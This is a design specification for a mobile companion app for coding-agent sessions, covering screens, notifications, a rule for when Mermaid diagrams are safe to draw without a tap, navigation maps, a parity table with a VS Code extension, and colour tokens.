- Purpose: choose the syntax colours of the code viewer, diffs, Markdown and tree views, editors and chat code blocks (palette and rules: §D.1 "Code themes").
  Stories: US-078 (Appearance setting), US-060 (code viewer). Entry: **Settings › Appearance › Code theme** (a row, value = the current theme) and the code
  viewer's ⋮ › **Code theme** (shown for files drawn with the code palette: code, diff, log, Markdown, JSON/YAML/TOML/XML, HTML, SVG, notebook; none for a
  spreadsheet, image, PDF or binary).
- A **picker** (`Fam.ui.pickerBody`, §0.6): a centred popup modal at every size, 8 px corners, filter field "Find a theme", one-line rows, footer **Done**.
  From the top: a **live preview** (4 lines of TypeScript and a 2-line diff, drawn by the same renderers as the app, with the theme name, its mode and a
  note when colours were adjusted for contrast) · the switch **Follow app light and dark** (on) · the rows.
- Rows (each with a leading icon and a 4-colour swatch on the theme's own background): on, one per **family** (16) with "Light · Dark", "Dark only" or
  "Light only" and "· N styles"; off, section "Light themes" then "Dark themes" with every **variant** (40). A tap applies at once (the app behind
  changes) and the picker stays open; the preview follows the highlighted row (pointer, focus, arrow keys), else the current theme; the check mark is the
  current choice. Typing filters by name.
- States: std; no match "No matches". There is no loading, offline or error state (local setting).
- Keyboard: ↓ from the filter enters the list, arrows / Home / End / letter move, Enter or Space picks, Esc closes. Screen reader: rows are `menuitemradio`
  with the family or variant name and mode; picking announces "Code theme: <name>".
- Layout: dialog at C / M / E / L.

**SC-100 · Diagram viewer · Overlay · M1 · frontend (owner item 2026-12-22; B3)**
- A drawn block full screen: a tap or Enter on a picture, or the box's full screen button (`Fam.ui.open('SC-100', {source, format?, title?})`; not a
  route; format defaults to mermaid). Full screen at every size, the content in one half beside a hinge like any overlay. Bar: title (the format's
  noun), and for a picture **Zoom out**, **Zoom in**, **Fit to screen**, then **Close**; a table or formula has **Close** only and scrolls. A picture
  is redrawn from its source for the app's light or dark look, fitted, one box that takes pinch, Ctrl/Cmd + wheel, drag, and the keys + - 0 and arrows
  (focus lands in the box). States: drawing "Drawing <noun>…"; error "<Noun> error: …" (one line). Esc closes.

**SC-103 · Code viewer · Overlay · M1 · frontend (B3, DEC-169)**
- A reply's code block, or a large item, full screen (`Fam.ui.open('SC-103', {title, text})` or `{title, bytes, preview}`; not a route). Bar: title
  (file name, else language), **Copy all** (not for a large item), **Close**. Body: the app's code viewer (files-01 `code`): wrap, find, go to line,
  paged lines. Nothing is written to disk. Esc closes.

**Mermaid blocks (owner item 2026-12-22, shared with familiar-vscode contract 0.3; B3: the shared box of "Reading replies")** — in chat messages and in
the Markdown viewer's Preview.
- A fenced ```` ```mermaid ```` block is the box above (noun "diagram"). The Source view is the highlighted code block, every line of it, so the code theme applies.
- **Default = Preview when the source parses.** A source that does not parse opens **Source** with one inline line above it, "Diagram error: <first line of
  the parser's message>" (at most 140 characters); Preview shows the same line instead of a picture.
- **A tap first, never a refusal** (DEC-191): **only a small, plain diagram draws on its own**; every other one shows the reason ("Large diagram (52 lines).",
  "This diagram has settings, data or text sizes of its own.", "This diagram has characters written as references.", "This kind of diagram does not say how large it is.", "This diagram took long to draw before.") with
  "The preview may be slow." and a **Show preview** button, and the tap draws it. The rule is familiar-vscode's (`auto-draw.js`), so a diagram behaves the same in
  both; the rows marked + are ours. A diagram is small and plain when all of these hold:
  | What | At most |
  |---|---|
  | size | 3,000 characters; 300 in one line; 50 lines, a `;` between two statements counting as a line |
  | links, in any spelling | 80 |
  | `&` signs (`a & b --> c & d` makes a link for every pair) | 8 |
  | `$` signs (a formula needs four, `$$...$$`; its macros expand without a bound) | 3 |
  | words of any kind of diagram, separated by spaces or by punctuation, whichever is more (US-154.3) | 400 |
  | `<br>`, any other tag and `\n` in labels | 10 |
  | settings and data | none: no `%%{...}%%` directive, no front matter, no `@`, no control or line separator character |
  | characters written as references | none: no `&` followed by a letter or `#` (`&dollar;`, `&#36;`, also `R&D`), no `#36;` (a colour that ends a style statement, `fill:#fff;`, is none) |
  | `style`, `classDef`, `linkStyle` + | paint only: `fill`, `stroke`, `color`, their opacity, width and dashes, `opacity`, `font-weight`, `font-style`; any other property (`font-size`, `letter-spacing`) asks, and so does a `stroke-dasharray` that is not whole numbers of 1 or more (`5 5`, `5px 2px` and `5\,5` draw; `0`, `0.0005` and `50%` ask) |
  | kind + | a measured one: flow chart, sequence, class, state, entity relationship, mind map, timeline, journey, git graph, pie, quadrant, XY chart, sankey; gantt, packet, block and every other kind ask |

  Why a rule for what is drawn, not a list of what is not: Mermaid parses and lays out in one task that cannot be interrupted, and two rounds of weighing the source
  were each passed by sources that froze the page (a `layout` setting, a font size, a date in another order). Measured 2026-12-24 on the reference desktop:
  | Source | Time |
  |---|---|
  | asks: `layout: swimlane`, 20 nodes and 30 links; a mind map of 8 long labels at 300 px; 20 gantt tasks to `9999-31-12` (YYYY-DD-MM) | 6.0 s; 14.7 s; over 25 s |
  | asks: 930 states on 10 lines, 2,900 characters | 3.1 s |
  | asks: a formula of nested macros in a message; a dash of 0.0005 | 22 s; no frame for 7 s |
  | draws, at the limits: 400 words of an entity relationship chart with 76 links; 400 words of a state chart with 76 links | 1.9 s; 1.7 s |
  | draws, at the limits: 80 links of a flow chart, half of them across the chain; 48 pairs of participants | 0.8 s; 0.8 s |
  | draws, at the limits: every other kind; an ordinary diagram | 0.02 to 0.7 s; about 0.1 s |

  Mermaid's own limits (50,000 characters, 500 links) are lifted, so what is tapped is drawn; a source of no kind Mermaid knows is an error. A drawing that took more
  than **500 ms** asks at the next mount of that source.
- **YAML aliases are refused** (`*name` in the front matter or in `@{...}` data): "Diagram error: YAML aliases (*name) are not supported in a diagram" above the
  source. Aliases of aliases double at each step, so 25 short lines froze the page and no tap could stop it. The vendored loader itself refuses them (NOTICE.md 6);
  the person's source is never rewritten, since Mermaid rewrites it once more before it reads it.
- **Preview:** drawn locally, never fetched (the renderer is a vendored Mermaid 12.4.1 loaded once from the app folder, `securityLevel: strict`, SVG labels,
  the drawn SVG cleaned); fitted to the width, 120-320 dp tall; **pinch, Ctrl/Cmd + wheel and, once zoomed, drag** act inside the box only (a plain wheel
  or a one-finger swipe at fit size still scrolls the page; the box is not a scroller), zoom 1x-8x of fit, + - 0 keys; a tap or Enter opens SC-100. Light
  or dark follows the app and the preview is drawn again when the app theme changes. The box is focusable with the name "Diagram, <type>. Press Enter to
  open it full screen, plus and minus to zoom"; Source is the text alternative.
- Libraries `files-18` (`Fam.lib.files.mermaid`) and `system-10`; chat renders it from `renderMarkdown`, the viewer from its fence parser. Not in tool
  output or diff text. NOTICE.md 6 records the licence (MIT). Cost: 5.5 MiB loaded on the first diagram only.
- Acceptance: F-062-M1..M4, PC-12, PC-28 (the rule, each kind and each limit), PC-31 (aliases), PC-35 (formulas and dashes) and RD-12 (hostile diagrams).

**SC-40 · Update available / What's new · Sh · M1 · proto-system**
- Stories: US-073, US-075, US-076, US-077 (security release cannot be skipped), US-109 (M3).
- Stages (script IS-10): Available ("Version 0.4.1 is available · 6.8 MiB" + notes) → Downloading (determinate
  progress text "42 %", no animation loop) → Verifying ("Checking signature…") → Ready ("Installs when you are not
  using the app, or now" **Install now** (one tap) / **Later**) → Installing (app restarts; "Sessions on your
  computers keep running. Notifications pause for a few seconds.") → What's new (after restart). Failure states:
  "Download failed. Retry" · "Signature did not match. The update was deleted; your version is unchanged." (tampered)
  · deferred "Waiting: a card needs your answer" (never installs while a card is pending, UX R-11). Another updater
  detected (M3): "Updates also come from a store on this phone. Choose one." 
- Layout: C bottom sheet; M+ dialog; CH full screen.

**SC-41 · Allow installing updates · Sh · M1 · proto-system**
- Stories: US-074. Explains the one-time "Install unknown apps" permission, **Open settings** (simulated system
  toggle page SC-73-style), re-checks on return; declined → "Check-only: you will be told about updates".

**SC-42 · Allow notifications · Sh · M1 · proto-system**
- Stories: US-056. Shown when the first session starts or is opened (not at first launch). **Allow** (simulated
  system dialog) / **Not now**; if denied, a dismissible one-line Sessions banner (§0.6) "Alerts are off. You will not be told when a
  session needs you. Turn on" (opens system settings simulation).

**SC-43 · App lock · S (covers all panes) · M1 · proto-system**
- Stories: US-071, US-054 (Open → unlock). Full-window cover with the app icon (`media/activity.svg` glyph), "Familiar
  is locked", **Unlock** (opens SC-73), "Use device PIN" fallback. Content behind is never visible (no blur of real
  content: solid `--fam-bg`). TT: prompt upper half. Enter = device-credential fallback.

**SC-73 · Biometric prompt (system, simulated) · Sys · M1 · proto-system**
- Stories: US-035, US-071, US-102, US-036/US-037 (signed answers). Bottom system sheet "Confirm it's you" + context
  line ("Allow once: npm run build on Studio desktop") + the system fingerprint glyph (the sheet's own symbol; the card's Allow once button
  never carries an icon, OF7) + **Use PIN** + **Cancel**. Prototype controls: tap the glyph = success after 600 ms;
  long-press = failure "Not recognised. Try again." (3 failures → "Too many attempts. Use PIN."); **Cancel** returns
  "cancelled" (the card stays Pending).

**SC-66 · Connection banner and status chip · Ov (banner) + component · M1 · proto-system**
- Stories: US-007, US-008 (route in chip), US-100.
- Chip states (word + icon, never colour alone): Connected (`pass`, "LAN" or "Tailscale" route) · Connecting
  (`loading~spin`) · Reconnecting · attempt n (`sync`) · No network (`debug-disconnect`) · Unreachable (`error`) ·
  Sign-in failed (`key`) · Identity changed (`shield`) · Paused (`debug-pause`, background policy).
- Banner (brief §19 O2: ONE 32 dp line at the top of the current pane, below the app bar, `role="status"`, neutral surface
  with a 1 px bottom border, no left bar): "Reconnecting to Studio desktop · attempt 2 · Retry now"; after 3 failures the
  text adds "Is your VPN on?" (expands inline, at most 2 more lines); restored: "Connected again" for 3 s then hides. When
  several banners apply, only the most important shows, with a "+N" chip that cycles through the rest.

**SC-68 · Version drift / known-bad version · Ov (icon popover + banner) · M1 · proto-system**
- Brief §19 O3, moved by owner feedback 2026-12-22 (OF6). Stories: US-012, US-077. **Drift in a session has no banner and no icon in the app bar**: the
  session's ⋮ menu starts with the row **Newer claude version**, which opens a small popover "claude 2.6.0 is newer than tested (≤ 2.5.x). Chat
  may miss details; Terminal always works." + **Open Terminal**; a 7 px warning dot on the ⋮ button marks it; ⋮ › Details lists the version. (In the SC-07 check-up it is a row.) Known-bad app version (a one-line banner): "This version of Familiar has a known
  problem. Update now." (cannot be dismissed when security-flagged).

**SC-67 · Keyboard shortcuts · Sh · M2 · proto-system**
- Stories: US-126. The table of `ux-large-screens.md` §4, grouped, with a note "No shortcut ever approves a card". R1 adds:
  Ctrl+K (search sessions on the list; in the message box Ctrl/Cmd+K opens the Command menu, SC-22: **by focus**, brief §35), Ctrl+N (new session), Ctrl+B (collapse / expand the sidebar), Ctrl+` (Terminal toggle),
  Ctrl+Shift+E (Files toggle), Shift+Tab (cycle the session's permission modes), Esc (stop the turn when nothing else is
  open; brief §24 S5), and removes the Ctrl+1/2/3 tab shortcuts.
  Opened by Ctrl+/ or Settings › Keyboard. C bottom sheet; M+ dialog.

**SC-75 · Snackbar / toast · Ov · M1 · proto-system**
- Generic transient message at the bottom (above bar and composer), ≤ 560 dp, one optional action, 4 s default,
  `role="status"`, pauses its timer while hovered or focused; SC-55 is its persistent variant with a countdown.
  Stories: US-019 (copied), every confirmation.

**SC-77 · While you were away (catch-up) · Ov (banner) + N · M1 · proto-system**
- Stories: US-058. After a reconnect with a gap > 5 min: one Sessions banner (one line, §0.6) and one notification "While you were away: 2
  done, 1 needs you" with **Show**; individual alerts only for items that still need action.

**SC-83 · Notification shade and heads-up (system, simulated) · Sys · M1 · proto-system**
- A simulated Android shade inside the frame: heads-up card slides from the top for 5 s (instant when reduced motion),
  the shade opens by the status-bar pull or the panel button "Open shade". Notifications grouped per computer with a
  summary; each updated in place, cancelled when answered anywhere; none for the session on screen. Hosts SC-44..48 and
  SC-77.

**SC-84 · Lock screen (system, simulated) · Sys · M1 · proto-system**
- Simulated phone lock screen (panel toggle "Phone locked"): clock, notifications in their **public** version ("A
  session needs you", no command, no path, UX-59) unless "Show details on the lock screen" is on. Open requires the
  simulated keyguard (tap "Unlock phone"), then the app lock (SC-43) if on.

**SC-44 · Needs you (notification, N-01) · N · M1 · proto-system**
- Stories: US-054, US-101 (M2). Title "Add rate limiter needs you" · text "Wants to run: rm -rf ./build && npm run b…"
  (truncated) · sub-text "Studio desktop · Atlas API" · actions **Deny** and **Open**. Never "Allow" (UX-58 A). Deny →
  sends deny directly (no unlock needed; Snackbar in app later "Denied from the notification"); Open → keyguard (if
  phone locked) → app lock (if on) → SC-15 with SC-24 full detail. Questions and plans: **Open** only.
- Channel "Needs you" (high importance, heads-up).

**SC-45 · Finished / failed (notification, N-02) · N · M1 · proto-system**
- Stories: US-055. "Update README badges is done" / "Refactor parser failed"; **Open**. Channels Finished (default) and
  Failed or stopped (default).

**SC-46 · Connection lost (notification, N-03) · N · M1 · proto-system**
- Stories: US-007. "Lost connection to Studio desktop. 1 session is working there." **Open**, **Retry**. Channel
  Connection (low). Only while a watched session runs there.

**SC-47 · Background connection (notification, N-04) · N · M1 · proto-system**
- Stories: US-057, US-101. Persistent, minimum importance: "Connected to 2 computers · 1 working · 1 needs you";
  **Disconnect** and **Lock now** (the next open asks for the app lock). Disappears 10 min after nothing works or waits (policy B); the panel's clock fast-forward shows it.

**SC-48 · Update ready (notification, N-05) · N · M1 · proto-system**
- Stories: US-075. "Familiar 0.4.1 is ready. Tap to finish the update." Channel Updates (low).

### A.6 Inventory summary

| Range | Count | Note |
|---|---|---|
| SC-01..SC-43 | 43 | IDs and names exactly as `aspects/ux.md` §2 |
| SC-44..SC-48 | 5 | = N-01..N-05 of `ux.md` |
| SC-49..SC-84 | 36 | new: parity views and flows, missing story surfaces, simulated system surfaces |
| SC-85 | 1 | new in R1 (brief §15 K3); rebuilt in R2 as the **Agents panel** (brief §30) |
| SC-86..SC-98 | 13 | new in R2: Bookmarks, Export session, Context window usage, MCP servers, Plugins, Hooks, Instructions and memory, Output style, Permission rules, Sandbox, Usage, Status, Workflow run (brief §25, §30, §31) |
| SC-99 | 1 | new in R3 (owner feedback 2026-12-22, OF2): Side question |
| SC-100..SC-101 | 2 | **new 2026-12-22**: SC-100 Diagram viewer (Mermaid), SC-101 Code theme picker (owner feedback; slots recorded in LIB-CLAIMS; SC-99 belongs to proto-chat) |
| SC-102 | 1 | **new 2026-12-22**: Decisions (the decision digest sheet; owner request via familiar-vscode; libs system-17, system-18) |
| SC-103..SC-108 | 6 | **new 2026-12-23 and 2026-12-24**: Code viewer, Chat history, Cache lifetime, Manage directory, Command view, Approvals popup (parity batches B3, B4, C and D1) |
| **Total** | **108** | IDs are final; new screens take SC-109+ (that needs `Fam.SCREEN_ID_LAST` raised and a stub file) and are announced to `proto-shell` and `proto-spec` |

Redirects and folded screens (R1): **SC-10** Projects, **SC-49** Background and **SC-50** Archived are redirects to SC-09
(brief §1); **SC-51** Search is the inline field of SC-09. **SC-01..SC-08** are the steps of one wizard (brief §13). SC-16
and SC-17 are views of one session reached by app-bar toggles, not tabs (brief §6). They keep their IDs.

---

## B. Navigation map

Destinations and main paths (sheets in §A list their own entry points; notifications enter at SC-15 or SC-24).

The sidebar (SC-09) is the home; there is no bottom bar, rail or tab destination (brief §1, §2). SC-10, SC-49, SC-50 and
SC-51 are redirects or inline parts of SC-09, so they are not nodes.

```mermaid
flowchart TD
  start([App start]) --> onboarded{Onboarded?}
  onboarded -->|no| W1[Wizard step 1 SC-01 Hello]
  W1 --> W2[Step 2 SC-02 Your computer]
  W2 --> W3[Step 3 SC-05 Say hi]
  W3 --> W4[Step 4 SC-04 Key]
  W4 --> W5[Step 5 SC-07 Check-up]
  W5 --> W6[Step 6 SC-08 Approvals]
  W6 --> W7[Step 7 Done]
  W7 --> SC09
  onboarded -->|yes| lock{App lock on?}
  lock -->|yes| SC43[SC-43 App lock]
  SC43 --> SC09
  lock -->|no| SC09[SC-09 Sessions sidebar]
  SC09 --> SC57[SC-57 Trash]
  SC09 --> SC15[SC-15 Session]
  SC09 --> SC11[SC-11 Project detail]
  SC09 --> SC12[SC-12 Folder picker]
  SC09 --> SC37[SC-37 Computers]
  SC09 --> SC39[SC-39 Settings]
  SC11 --> SC14[SC-14 New session]
  SC12 --> SC14
  SC09 --> SC14
  SC14 --> SC15
  SC11 --> SC15
  SC11 --> SC29[SC-29 Explorer]
  SC37 --> SC38[SC-38 Computer detail]
  SC38 --> SC07
  SC39 --> SC65[SC-65 About and diagnostics]
```

Inside a session (app-bar toggles and the support pane; no tabs):

```mermaid
flowchart LR
  SC15[SC-15 Chat] -->|terminal toggle| SC16[SC-16 Terminal]
  SC15 -->|files toggle| SC17[SC-17 Files]
  SC15 -->|agents chip| SC85[SC-85 Agents panel]
  SC85 --> SC98[SC-98 Workflow run]
  SC15 -->|slash button| SC22[SC-22 Command menu]
  SC22 --> SC86[SC-86 to SC-97 menu screens]
  SC15 -->|context ring| SC88[SC-88 Context usage]
  SC17 --> SC31[SC-31 Preview]
  SC31 --> SC32[SC-32 Text editor]
  SC31 --> SC33[SC-33 CSV grid]
  SC31 --> SC63[SC-63 HTML editor]
  SC31 --> SC36[SC-36 Hex]
  SC31 --> SC69[SC-69 Image]
  SC15 --> SC24[SC-24 Permission card]
  SC15 --> SC27[SC-27 Plan review]
  SC15 -->|more menu| SC19[SC-19 Session menu]
  SC15 -->|more menu| SC62[SC-62 Changes]
  SC19 --> SC20[SC-20 Move]
  SC19 --> SC55[SC-55 Remove 60 s]
  SC19 --> SC56[SC-56 Delete plan]
  SC19 --> SC60[SC-60 Recent output]
```

Notification entry (flow 3.4 of `ux.md`, MVP rule: Deny + Open, never Allow from the notification):

```mermaid
flowchart TD
  n44[SC-44 Needs you] -->|Deny| denied([Denied, no unlock])
  n44 -->|Open| locked{Phone locked?}
  locked -->|yes| kg[SC-84 Unlock phone]
  locked -->|no| applock
  kg --> applock{App lock on?}
  applock -->|yes| SC43[SC-43 then SC-73]
  applock -->|no| card[SC-24 Full card]
  SC43 --> card
  card -->|Allow once| bio[SC-73 Biometric]
  card -->|Deny| denied
  bio --> sent([Answered here])
```

Back behaviour: the top overlay closes first (including the modal sidebar drawer); then the support pane; then below 840 dp
the session returns to the list; then the destination's stack; at the destination root (the list), Back leaves the app
(simulated: the frame shows the launcher placeholder). A deep link builds the synthetic stack Sessions → session → card
(UX-05).

---

## C. Session-management parity with familiar-vscode

Source: familiar-vscode `package.json` and `docs/concepts.md`. The parity baseline is now **familiar-vscode 0.1.7 @ 9f7bd48**
(`prototype/PARITY.md` §12, P-129..P-137, and the deliberate differences DD-R1, DD-R1E, DD-I, DD-J); the tables below were
written against 0.1.4 and list **51 commands, 4 views, 3 welcome texts, 13 settings, 2 colours, 2 submenus, 1 walkthrough,
14 behaviours**. Items added in 0.1.5-0.1.7 are tracked in PARITY.md §12, not re-listed here [UNVERIFIED: this table was
not re-diffed against 0.1.7]. Gesture key: tap, long-press (= right-click / Shift+F10 with keyboard or mouse), overflow (⋮ /
⋯ in the app bar, a section header or a group header), swipe (the P-129 row swipe action; there are no permanent inline row
buttons, brief §21 P1).

**R1 reading rule for the tables below** (brief §1, §13 I2, §22 Q3): Background, Archived and Projects are no longer
views; they are sections and groupings of SC-09. Wherever a row or cell names SC-49, SC-50 or SC-10, read it as "SC-09
(the Background-only filter, the Archived section, Group › Project)". "Inbox / Background overflow" means the SC-09 View
menu (⋮) or the section ⋯. The "Group by folder" and "Group in my own groups" app-bar toggles are the View menu's
**Group › Project** and **Groups…** (SC-53). "Inline `debug-stop` / `inbox` buttons" are the row swipe action or a menu
item. All menus use `Fam.ui.menu` with icons (§0.6).

### C.1 Commands
| familiar-vscode command (title) | Mobile equivalent | SC | Gesture / menu | Milestone |
|---|---|---|---|---|
| familiar.refresh (Refresh) | Pull to refresh; overflow "Refresh" | SC-09, SC-49, SC-50, SC-10, SC-11, SC-37 | pull, overflow | M1 |
| familiar.newSession (New Session (This Project)) | "New session" in the current project | SC-11 → SC-14 | button; Ctrl+N | M1 |
| familiar.newSessionIn (New Session in Folder…) | "New session in folder…" | SC-10 → SC-12 → SC-14 | app-bar `add` | M1 |
| familiar.open (Open) | Open the session's chat | SC-15 | tap row | M1 |
| familiar.moveHere (Move to This Project) | "Move to current project" (only for outside/overlap sessions) | SC-19 → SC-20 | long-press menu | M2 |
| familiar.moveToFolder (Move to Folder…) | "Move to folder…" | SC-19 → SC-12 → SC-20 | long-press menu | M2 |
| familiar.attach (Attach to Terminal) | "Open in Terminal" / Terminal tab | SC-19, SC-16 | menu; tab | M1 |
| familiar.sendToBackground (Send to Background) | **Omitted**: the phone has no chat panel; every session the phone starts or continues already runs in the background. The reverse hand-off (ask VS Code to send its panel session to the background) is US-123 (Later) | — | — | Later (US-123) |
| familiar.rename (Rename…) | Rename session | SC-54 | menu; tap title | M2 |
| familiar.moveToGroup (Move to Group…) | Move to group | SC-78 | menu (custom mode) | M2 |
| familiar.ungroup (Remove from Group) | Remove from group | SC-19 | menu (custom mode) | M2 |
| familiar.newGroup (New Group…) | New group | SC-54 (new-group mode) | SC-49 app-bar `new-folder`; SC-53 | M2 |
| familiar.renameAlias (Rename Alias…) | Rename alias | SC-54 (alias mode) | SC-59 folder menu; SC-11 overflow | M2 |
| familiar.resetAlias (Reset Alias) | Reset alias | SC-54, SC-59 | menu | M2 |
| familiar.groupByFolder.background | Group by folder | SC-49, SC-53 | app-bar toggle `root-folder` | M2 |
| familiar.groupByCustom.background | Group in my own groups | SC-49, SC-53 | app-bar toggle `list-tree` | M2 |
| familiar.renameGroup (Rename Group…) | Rename group | SC-54 | group header menu SC-59 | M2 |
| familiar.deleteGroup (Delete Group) | Delete group (sessions kept, Undo) | SC-59, SC-53, SC-75 | group header menu | M2 |
| familiar.stop (Stop) | Stop | SC-19; inline `debug-stop` on running rows of SC-49 at medium width and up | menu; inline | M2 |
| familiar.kill (Kill) | Kill… with confirm | SC-58 | menu | M2 |
| familiar.respawn (Restart on Current Version) | Restart on current version | SC-19 | menu | M2 |
| familiar.remove (Remove from Background) | Remove with 60 s Restore | SC-55 | menu | M2 |
| familiar.deletePermanently (Delete Permanently…) | Delete permanently with plan | SC-56 | menu | M2 |
| familiar.restoreDeleted (Restore Deleted Session…) | Restore deleted session | SC-57 | SC-09 View menu (⋮) | M2 |
| familiar.archive (Archive) | Archive | SC-19 | menu | M2 |
| familiar.unarchive (Unarchive) | Unarchive | SC-50 inline `inbox`; SC-19 | inline; menu | M2 |
| familiar.logs (Show Recent Output) | Show recent output | SC-60 | menu (background) | M2 |
| familiar.copyId (Copy Session ID) | Copy session id | SC-19 | menu | M1 |
| familiar.copyTitle (Copy Title) | Copy title | SC-19 | menu | M1 |
| familiar.copyPath (Copy Directory) | Copy folder (sessions and folder groups) | SC-19, SC-59 | menu | M1 |
| familiar.openAgentView (Open Agent View in Terminal) | "Open agent view in Terminal" (SC-16 agent-view mode) | SC-49 overflow → SC-16 | overflow | M2 |
| familiar.openSettings (Settings) | Settings › Sessions | SC-39 | Computers overflow; list overflow | M1 |
| familiar.search (Search Sessions…) | Search | SC-51 | app-bar `search`; Ctrl+K | M2 (titles), M3 (text) |
| familiar.clearSearch (Clear Search) | Clear search | SC-51 | `clear-all` | M2 |
| familiar.sort (Sort Sessions…) | Sort | SC-52 | overflow `list-ordered` | M2 |
| familiar.expandAll.projects / collapseAll.projects | Expand all / Collapse all | SC-11 | overflow | M2 |
| familiar.expandAll.background / collapseAll.background | Expand all / Collapse all | SC-49 | overflow | M2 |
| familiar.expandAll.search / collapseAll.search | Expand all / Collapse all | SC-51 | overflow | M2 |
| familiar.openInChatPanel (Retry in Chat Panel) | **Omitted**: no chat panel on the phone; Open (SC-15) is the equivalent | — | — | — |
| familiar.group.stop (Stop All Sessions) | Stop all sessions | SC-59 | group header menu | M2 |
| familiar.group.kill (Kill All Sessions…) | Kill all with one confirm listing working ones | SC-59 → SC-58 | group header menu | M2 |
| familiar.group.archive (Archive All Sessions) | Archive all | SC-59 | group header menu | M2 |
| familiar.group.unarchive (Unarchive All Sessions) | Unarchive all | SC-59 (Archived) | group header menu | M2 |
| familiar.group.remove (Remove All from Background) | Remove all, one 60 s Restore | SC-59 → SC-55 | group header menu | M2 |
| familiar.group.removeArchived (Remove All from Archived) | Remove all from Archived | SC-59 → SC-55 | group header menu | M2 |
| familiar.group.delete (Delete All Sessions…) | Delete all with plan | SC-59 → SC-56 | group header menu | M2 |
| familiar.group.moveHere (Move All to This Project) | Move all to current project | SC-59 → SC-20 | group header menu | M2 |
| familiar.group.moveToFolder (Move All to Folder…) | Move all to folder (≤ 4 at a time) | SC-59 → SC-12 → SC-20 | group header menu | M2 |

Count: 51 commands; 49 mapped, 2 omitted with reason (sendToBackground, openInChatPanel).

### C.2 Views, welcome texts, submenus, walkthrough
| familiar-vscode | Mobile | SC |
|---|---|---|
| View Projects (`familiar.projects`) | SC-09 grouped by Project, and Project detail (folder tree, "In Visual Studio Code" node, compacted sub-folders) | SC-09 (SC-10 redirect), SC-11 |
| View Background | Background sessions inline in SC-09's state sections, with the `layers` icon and the View menu's "Background only" filter (DD-R1) | SC-09 (SC-49 redirect) |
| View Archived | The collapsed Archived section of SC-09 (DD-R1) | SC-09 (SC-50 redirect) |
| View Search | The inline search field of SC-09 | SC-09 (SC-51) |
| Welcome "No Claude session in this folder yet." | SC-11 empty: "No session in this folder yet." + New session + New session in folder… | SC-11 |
| Welcome "No background session yet…" | SC-49 empty | SC-49 |
| Welcome "No archived session." | SC-50 empty | SC-50 |
| Submenus "This Project's Sessions" (background, archived) | Overflow "This project's sessions" → SC-59 on the current project's folder group | SC-49, SC-50 |
| Walkthrough (7 steps) | The 7-step "Set up Familiar" wizard SC-01..SC-08 (different steps: computer setup first, brief §13, §20) | SC-01 |

### C.3 Settings
| familiar-vscode setting | Mobile | SC |
|---|---|---|
| familiar.archiveAfterDays (14) | Settings › Sessions › "Archive after N days" (0 = never) | SC-39 (Later behaviour per US-094 out of scope; shown) |
| familiar.keepOnClose | **Omitted**: there is no chat tab on the phone; leaving a session never stops it (US-052) | — |
| familiar.continueOnClose | **Omitted**: same reason | — |
| familiar.autoHandoff | **Omitted**: the phone never takes a session from VS Code; it shows it read-only (US-049) | — |
| familiar.notify | Settings › Notifications › "Needs you" channel (and Android channel settings) | SC-39 |
| familiar.pollSeconds, familiar.hiddenPollSeconds | **Replaced** by hook events + the background connection policy (refresh is event-driven; 60 s reconciliation) | SC-39 Background connection |
| familiar.claudePath | Per computer `claude` path | SC-38, SC-07 fix "Set path" |
| familiar.otherFolderOpen | **Omitted**: the phone opens a session of any folder directly (no window folder limit); "Move to current project" stays available | — |
| familiar.move.addPreviousFolder | Checkbox in SC-20 confirm "Keep access to the previous folder" (off by default) | SC-20 |
| familiar.background.groupBy | Group by (folder, custom; plus phone-only none, computer) | SC-53, SC-39 |
| familiar.sortBy | Sort (6 modes) | SC-52, SC-39 |
| familiar.searchIndexMaxMB | **Omitted**: the transcript index lives on the computer (US-104, M3) | — |
| Restricted Mode (untrusted workspaces capability) | Folder trust hand-off | SC-13 |

### C.4 Colours and behaviours
| familiar-vscode | Mobile | SC |
|---|---|---|
| Colour `familiar.otherFolder` | **Dropped on mobile** (brief §14.3; place is the icon's shape, DEC-165; deliberate difference in PARITY.md). The token is removed from §D.1 | — |
| Colour `familiar.failed` | `--fam-status-killed` | all lists |
| Status icon matrix (`docs/status-icons.md`, `model.js` `statusOf`, `locationOf`, `isForked`) | §D.2, `Fam.model.iconOf`, `Fam.statusIcon` | all lists, SC-15 app bar, SC-85 |
| Overlap purple (`charts.purple`) | **Dropped on mobile** (brief §14.3) | — |
| Status sort order (`STATUS_ORDER`) | SC-52 "Status: needs you first"; SC-09 sections | SC-09, SC-52 |
| Row description `· 5m` + state word for needs input / failed / interrupted / rewound (`describe`, `stateWord`) | Row line 2 (state word always shown on the phone) | session rows |
| Tooltip rows (`tooltipRows`, `tooltips.js`) | SC-19 Details; pointer hover tooltip at medium+ | SC-19, rows |
| Folder tooltip (alias, path, state counts) | Project group header subline + hover tooltip | SC-09 (Project grouping) |
| Accessible label (`accessibleLabel`) | Row accessible name (§0.5) | session rows |
| One row per conversation (`dedupeBySession`, `hiddenJobs`) | Same rule; Details shows "Also hides 2 older jobs of this conversation" | session rows, SC-19 |
| Remove from Background: deferred 60 s, cancelled by use, overdue removal skipped | Same | SC-55 |
| Delete Permanently: refuse while running, plan, trash with manifest, history not edited | Same | SC-56 |
| Restore from trash via manifest | Same | SC-57 |
| Move: refuse in panel or terminal, stop idle first, skip working, wait ≤ 20 s, ≤ 4 at a time, same id | Same | SC-20 |
| Groups: folder default, current folder first, "Unknown folder" last, aliases, custom groups with Ungrouped last, empty groups kept | Same (phone-local storage, DEC-32) | SC-49, SC-53 |
| Archive: manual or automatic after N days without a process; Unarchive returns to Ungrouped | Same | SC-50 |
| Chat Panel node in Projects | "In Visual Studio Code" node | SC-11 |
| Notice when a session moved into a chat panel stopped background tasks | Banner in SC-15 "Now open in Visual Studio Code. 2 background tasks it was running were stopped." | SC-15 |
| Multi-window locks (`familiar-locks`) | **Omitted**: one phone client; host-side detail | — |

---

## D. Visual language

### D.1 Colour tokens (light and dark)
VS Code values fetched 2026-12-21 from the VS Code colour registry (MIT), `github.com/microsoft/vscode` branch `main`:
`src/vs/platform/theme/common/colors/chartsColors.ts`, `baseColors.ts`, `editorColors.ts`, and
`src/vs/workbench/contrib/terminal/common/terminalColorRegistry.ts`. Familiar's own colours from familiar-vscode
`package.json:1043-1064`. `charts.blue` is defined as `editorInfo.foreground`, so its values are that token's.

| CONTRACT token | familiar-vscode source | VS Code / Familiar id | Light | Dark | Used for |
|---|---|---|---|---|---|
| `--fam-status-idle` | familiar-vscode `docs/status-icons.md` `idle` | — | `#6A45D9` | `#8B6CF0` | Idle (saved, interrupted, live with nothing pending); the context pie; the branch and merged tags |
